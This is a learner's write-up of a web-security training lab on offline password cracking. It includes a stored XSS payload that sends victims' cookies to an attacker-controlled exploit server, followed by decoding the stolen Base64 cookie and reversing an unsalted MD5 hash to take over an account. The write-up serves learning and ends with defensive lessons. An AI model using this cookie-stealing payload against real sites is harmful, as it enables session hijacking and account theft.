## Lab: Offline password cracking

- **Vulnerability:** Weak credential storage in persistent cookie combined with Stored 
  - Cross-site Scripting (XSS) 

- **Payload/Technique:**
  - cookie format: base64(usernamer:md5(password))
  - XSS Stealing payload: <script>document.location='https://MY-EXPLOIT-SERVER-ID.exploit-server.net/'+document.cookie</script>
  - Online/Offline Cracking: MD5 reversing via search engine lookup 

- **What I did:** I logged into my account (wiener:peter) with "Stay logged in" option checked. I inspected the cookie in Burpe and saw it was Base64 encoded.
  - After decoding it, I realized the structure was username:md5(password). I found that the comment section on the blog is vulnerable to XSS. So I pasted a 
  - malicious script payload that forced anyone reading the comment to send their session cookies to my exploit server's access log.
  - Once carlos viewed the page, I opened my exploit server log, found his stolen stay-logged-in cookie, and decode it from Base64 using burpe decoder.
  - I then extracted carlo's MD5 password hash (26323c16d5f4dabff3bb136f2460a943) and pasted it into a search engine, this instantly reveeal that the plaintext 
  - password is (onceuponatime)
  - I logged into carlos's account and deleted it to solve the lab

- **Why it worked:**The website trusted a cookie made of entirely static data and used MD5, a fast, outdated hashing algorithm without a salt. Because MD5 hashes
  - are always identical for the same input and have been computed billions of times over, it is trivial to crack them instantly using lookups or offline cracking
  - tools without needing to interact with the target server. 

- **Key concept:** Encoding is not encryption: Base64 is only a data format change. Anyone can decode it instantly without a key, making it useless for protecting sensitive data.
  - Unsalted, fast hashes are weak: Algorithms like MD5 are designed for speed, not security. Without a unique random string (a salt) mixed in, passwords can be completely unmasked 
    - via simple pre-computed database lookups.
 

- **Obstacle faced:** I had zero prior XSS knowledge going in and had to reference the solution for the exact payload syntax. To actually count this as understood rather than copied, 
  - here are the mechanics of how the script worked:
    - <script>...</script>: This tells the victim's browser to stop treating my comment as text and start executing it as live Javascript code.
    - document.location = '...': This is a JavaScript command that instantly hijack the victim's browser window and redirects them to a new websites(my exploit server).
    - +document.cookie: This grabs all the private cookies currently saved in the victim's browser for this web app and glues them onto the end of the URL.
    - The Result: When carlos viewed the blog, his browser secretly sent a request too my server That looked like http://unique_id...-my-exploit-server.net .The web page never changed for him,
    - but his secret cookie was saved cleanly in my server logs 

- **Real world relevance:**Many older web frameworks and applications still use weak algorithms like MD5 or SHA1 to handle "Remember me" functions. If a developer uses these predictable
  - patterns, a hacker who gains access to the database or steals a cookie via a secondary flaw (like XSS) can effortlessly read everyone's real-text passwords. Modern applications prevent
  - this by using heavy algorithms like bcrypt and purely random session identifiers..

